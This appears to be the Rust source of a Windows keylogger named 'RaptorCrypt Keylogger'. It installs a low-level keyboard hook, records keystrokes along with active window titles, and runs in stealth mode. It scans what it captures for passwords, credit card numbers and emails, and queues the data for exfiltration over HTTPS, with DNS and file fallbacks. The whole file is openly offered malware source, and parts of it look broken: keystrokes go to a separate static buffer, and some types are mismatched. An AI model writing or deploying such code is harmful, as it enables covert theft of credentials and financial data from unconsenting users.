use std::env;
use std::process;
use std::thread;
use std::time::{Duration, Instant};
use std::sync::{Arc, Mutex};
use tokio::runtime::Runtime;
use serde::{Deserialize, Serialize};
use chrono::{Utc, DateTime};
use regex::Regex;
use windows::Win32::Foundation::*;
use windows::Win32::UI::WindowsAndMessaging::*;
use windows::Win32::UI::Input::KeyboardAndMouse::*;
use windows::Win32::System::Threading::*;
use windows::Win32::System::LibraryLoader::*;

mod ai_analyzer;
mod stealth;
mod exfiltration;

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct KeystrokeData {
    pub timestamp: DateTime<Utc>,
    pub window_title: String,
    pub process_name: String,
    pub key_code: u32,
    pub key_char: String,
    pub shift_pressed: bool,
    pub ctrl_pressed: bool,
    pub alt_pressed: bool,
    pub caps_lock: bool,
}

#[derive(Serialize, Deserialize, Debug)]
pub struct KeyloggerStats {
    pub total_keystrokes: u64,
    pub sensitive_data_found: u32,
    pub passwords_captured: u32,
    pub credit_cards_found: u32,
    pub emails_found: u32,
    pub uptime_seconds: u64,
    pub last_activity: DateTime<Utc>,
}

pub struct NeuroKeylogger {
    stats: Arc<Mutex<KeyloggerStats>>,
    keystroke_buffer: Arc<Mutex<Vec<KeystrokeData>>>,
    ai_analyzer: ai_analyzer::DataAnalyzer,
    exfil_manager: exfiltration::ExfiltrationManager,
    start_time: Instant,
}

impl NeuroKeylogger {
    pub fn new() -> Result<Self, Box<dyn std::error::Error>> {
        let stats = KeyloggerStats {
            total_keystrokes: 0,
            sensitive_data_found: 0,
            passwords_captured: 0,
            credit_cards_found: 0,
            emails_found: 0,
            uptime_seconds: 0,
            last_activity: Utc::now(),
        };

        let ai_analyzer = ai_analyzer::DataAnalyzer::new()?;

        // Initialize exfiltration manager
        let exfil_config = exfiltration::ExfilConfig {
            primary_method: exfiltration::ExfilMethod::HTTPS,
            backup_methods: vec![
                exfiltration::ExfilMethod::DNS,
                exfiltration::ExfilMethod::File,
            ],
            encryption_key: "RaptorCrypt_Keylogger_2025".to_string(),
            max_batch_size: 100,
            exfil_interval: Duration::from_secs(300), // 5 minutes
            retry_attempts: 3,
            retry_delay: Duration::from_secs(10),
        };

        let exfil_manager = exfiltration::ExfiltrationManager::new(exfil_config);

        Ok(NeuroKeylogger {
            stats: Arc::new(Mutex::new(stats)),
            keystroke_buffer: Arc::new(Mutex::new(Vec::new())),
            ai_analyzer,
            exfil_manager,
            start_time: Instant::now(),
        })
    }

    pub fn start_logging(&mut self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🔑 Starting RaptorCrypt Keylogger v1.0");
        println!("🎯 Monitoring keystrokes with AI analysis");

        // Initialize stealth mode
        stealth::init_stealth_mode()?;

        // Start exfiltration loop
        self.exfil_manager.start_exfiltration_loop();

        // Setup keyboard hook
        self.setup_keyboard_hook()?;

        // Start analysis thread
        let analyzer = self.ai_analyzer.clone();
        let buffer = Arc::clone(&self.keystroke_buffer);
        let stats = Arc::clone(&self.stats);
        let exfil_manager = self.exfil_manager.clone();

        thread::spawn(move || {
            Self::analysis_thread(analyzer, buffer, stats, exfil_manager);
        });

        // Start stats reporting
        let stats = Arc::clone(&self.stats);
        thread::spawn(move || {
            Self::stats_thread(stats);
        });

        // Keep main thread alive
        loop {
            thread::sleep(Duration::from_secs(1));

            // Update uptime
            let mut stats = self.stats.lock().unwrap();
            stats.uptime_seconds = self.start_time.elapsed().as_secs();
        }
    }

    fn setup_keyboard_hook(&self) -> Result<(), Box<dyn std::error::Error>> {
        unsafe {
            // Get current thread ID
            let thread_id = GetCurrentThreadId();

            // Set up the keyboard hook
            let hook = SetWindowsHookExA(
                WH_KEYBOARD_LL,
                Some(Self::keyboard_proc),
                HINSTANCE::default(),
                0,
            );

            if hook.is_invalid() {
                return Err("Failed to install keyboard hook".into());
            }

            println!("✅ Keyboard hook installed successfully");

            // Message loop to keep hook alive
            let mut msg = MSG::default();
            while GetMessageA(&mut msg, HWND::default(), 0, 0).as_bool() {
                TranslateMessage(&msg);
                DispatchMessageA(&msg);
            }

            // Cleanup
            UnhookWindowsHookEx(hook);
        }

        Ok(())
    }

    unsafe extern "system" fn keyboard_proc(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT {
        if code >= 0 {
            let kb_struct = &*(lparam.0 as *const KBDLLHOOKSTRUCT);

            // Only process key down events
            if wparam.0 as u32 == WM_KEYDOWN {
                Self::process_keystroke(kb_struct);
            }
        }

        CallNextHookEx(HHOOK::default(), code, wparam, lparam)
    }

    fn process_keystroke(kb_struct: &KBDLLHOOKSTRUCT) {
        // Get current window information
        let window_title = Self::get_active_window_title();
        let process_name = Self::get_active_process_name();

        // Convert virtual key to character
        let key_char = Self::vk_to_char(kb_struct.vkCode);

        // Check modifier keys
        let shift_pressed = Self::is_key_pressed(VK_SHIFT.0 as u32);
        let ctrl_pressed = Self::is_key_pressed(VK_CONTROL.0 as u32);
        let alt_pressed = Self::is_key_pressed(VK_MENU.0 as u32);
        let caps_lock = Self::is_key_pressed(VK_CAPITAL.0 as u32);

        let keystroke = KeystrokeData {
            timestamp: Utc::now(),
            window_title,
            process_name,
            key_code: kb_struct.vkCode,
            key_char: key_char.clone(),
            shift_pressed,
            ctrl_pressed,
            alt_pressed,
            caps_lock,
        };

        // Add to global buffer (simplified - in real implementation use proper global state)
        // For now, we'll use a static buffer
        unsafe {
            static mut KEYSTROKE_BUFFER: Option<Arc<Mutex<Vec<KeystrokeData>>>> = None;
            static INIT: std::sync::Once = std::sync::Once::new();

            INIT.call_once(|| {
                KEYSTROKE_BUFFER = Some(Arc::new(Mutex::new(Vec::new())));
            });

            if let Some(ref buffer) = KEYSTROKE_BUFFER {
                let mut buffer = buffer.lock().unwrap();
                buffer.push(keystroke);
            }
        }

        // Print keystroke for debugging (only printable characters)
        if key_char.len() > 0 && !ctrl_pressed && !alt_pressed {
            print!("{}", key_char);
        }
    }

    fn get_active_window_title() -> String {
        unsafe {
            let hwnd = GetForegroundWindow();
            let mut title = [0u16; 512];
            let len = GetWindowTextW(hwnd, &mut title);
            String::from_utf16_lossy(&title[..len as usize])
        }
    }

    fn get_active_process_name() -> String {
        unsafe {
            let hwnd = GetForegroundWindow();
            let mut pid = 0u32;
            GetWindowThreadProcessId(hwnd, Some(&mut pid));

            // In a real implementation, you'd get the process name from PID
            format!("Process_{}", pid)
        }
    }

    fn vk_to_char(vk: u32) -> String {
        match vk {
            0x41..=0x5A => { // A-Z
                let base = if Self::is_key_pressed(VK_SHIFT.0 as u32) { b'A' } else { b'a' };
                ((vk as u8 - 0x41) + base) as char
            },
            0x30..=0x39 => { // 0-9
                if Self::is_key_pressed(VK_SHIFT.0 as u32) {
                    match vk {
                        0x30 => ")", 0x31 => "!", 0x32 => "@", 0x33 => "#",
                        0x34 => "$", 0x35 => "%", 0x36 => "^", 0x37 => "&",
                        0x38 => "*", 0x39 => "(",
                        _ => "",
                    }
                } else {
                    ((vk as u8 - 0x30) + b'0') as char
                }
            },
            0x20 => " ", // Space
            0x0D => "\n", // Enter
            0x09 => "\t", // Tab
            0x08 => "\x08", // Backspace
            _ => "",
        }.to_string()
    }

    fn is_key_pressed(vk: u32) -> bool {
        unsafe {
            (GetAsyncKeyState(vk as i32) & 0x8000) != 0
        }
    }

    fn analysis_thread(
        analyzer: ai_analyzer::DataAnalyzer,
        buffer: Arc<Mutex<Vec<KeystrokeData>>>,
        stats: Arc<Mutex<KeyloggerStats>>,
        exfil_manager: exfiltration::ExfiltrationManager,
    ) {
        loop {
            thread::sleep(Duration::from_secs(30)); // Analyze every 30 seconds

            let keystrokes = {
                let mut buffer = buffer.lock().unwrap();
                let data = buffer.clone();
                buffer.clear(); // Clear buffer after analysis
                data
            };

            if keystrokes.is_empty() {
                continue;
            }

            // Convert keystrokes to string for analysis
            let keystroke_text = keystrokes.iter()
                .map(|k| k.key_char.clone())
                .collect::<String>();

            // Analyze keystrokes for sensitive data
            let analysis_result = analyzer.analyze_keystrokes(&keystroke_text);

            // Update stats
            let mut stats = stats.lock().unwrap();
            stats.total_keystrokes += keystrokes.len() as u64;
            stats.sensitive_data_found += analysis_result.sensitive_items;
            stats.passwords_captured += analysis_result.passwords;
            stats.credit_cards_found += analysis_result.credit_cards;
            stats.emails_found += analysis_result.emails;
            stats.last_activity = Utc::now();

            // Add analyzed data to exfiltration queue
            if !keystroke_text.is_empty() {
                exfil_manager.add_data(keystroke_text);
            }

            // Update adaptive behavior based on analysis
            if analysis_result.sensitive_items > 0 {
                exfil_manager.update_adaptive_behavior("sensitive_app");
            }
        }
    }



    fn stats_thread(stats: Arc<Mutex<KeyloggerStats>>) {
        loop {
            thread::sleep(Duration::from_secs(60)); // Report every minute

            let stats = stats.lock().unwrap();
            println!("📊 Keylogger Stats - Keystrokes: {}, Sensitive: {}, Passwords: {}, Uptime: {}s",
                    stats.total_keystrokes,
                    stats.sensitive_data_found,
                    stats.passwords_captured,
                    stats.uptime_seconds);
        }
    }
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let args: Vec<String> = env::args().collect();

    if args.len() > 1 && args[1] == "--help" {
        println!("RaptorCrypt Keylogger v1.0");
        println!("Usage: {} [options]", args[0]);
        println!("Options:");
        println!("  --stealth    Run in stealth mode");
        println!("  --no-ai      Disable AI analysis");
        return Ok(());
    }

    let mut keylogger = NeuroKeylogger::new()?;
    keylogger.start_logging()?;

    Ok(())
}